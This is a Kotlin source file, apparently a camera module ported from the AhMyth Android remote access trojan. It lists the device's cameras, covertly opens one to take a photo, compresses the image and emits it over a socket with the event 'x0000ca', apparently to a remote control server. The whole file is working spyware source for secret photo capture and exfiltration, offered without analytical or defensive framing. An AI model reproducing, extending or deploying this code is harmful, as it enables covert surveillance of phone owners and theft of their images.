package ahmyth.mine.king.ahmyth

import android.content.Context
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.hardware.Camera
import android.util.Log
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream

class CameraManager(private val context: Context) {

    private var camera: Camera? = null
    private var cameraCallback: Camera.PictureCallback? = null

    companion object {
        private const val TAG = "CameraManager"
    }

    fun findCameraList(): JSONObject? {
        return try {
            val packageManager = context.packageManager
            if (!packageManager.hasSystemFeature(PackageManager.FEATURE_CAMERA)) {
                return null
            }

            val cameras = JSONObject()
            val list = JSONArray()
            cameras.put("camList", true)

            val numberOfCameras = Camera.getNumberOfCameras()
            for (i in 0 until numberOfCameras) {
                val info = Camera.CameraInfo()
                Camera.getCameraInfo(i, info)

                val jo = JSONObject()
                when (info.facing) {
                    Camera.CameraInfo.CAMERA_FACING_FRONT -> jo.put("name", "Front")
                    Camera.CameraInfo.CAMERA_FACING_BACK -> jo.put("name", "Back")
                    else -> jo.put("name", "Other")
                }
                jo.put("id", i)
                list.put(jo)
            }

            cameras.put("list", list)
            cameras
        } catch (e: Exception) {
            Log.e(TAG, "Error finding camera list", e)
            null
        }
    }

    fun startUp(cameraId: Int) {
        try {
            camera = Camera.open(cameraId)
            camera?.startPreview()

            cameraCallback = Camera.PictureCallback { data, _ ->
                sendPhoto(data)
                releaseCamera()
            }

            camera?.takePicture(null, null, cameraCallback)
        } catch (e: Exception) {
            Log.e(TAG, "Error starting camera", e)
            releaseCamera()
        }
    }

    private fun sendPhoto(data: ByteArray) {
        try {
            val bitmap = BitmapFactory.decodeByteArray(data, 0, data.size)
            if (bitmap == null) return

            val bos = ByteArrayOutputStream()
            bitmap.compress(Bitmap.CompressFormat.JPEG, 20, bos)
            val byteArray = bos.toByteArray()

            val json = JSONObject()
            json.put("image", true)
            json.put("buffer", byteArray)

            val socket = ConnectionManager.getSocket()
            socket?.emit("x0000ca", arrayOf(json))
        } catch (e: Exception) {
            Log.e(TAG, "Error sending photo", e)
        }
    }

    private fun releaseCamera() {
        camera?.let {
            it.stopPreview()
            it.release()
            camera = null
        }
    }
}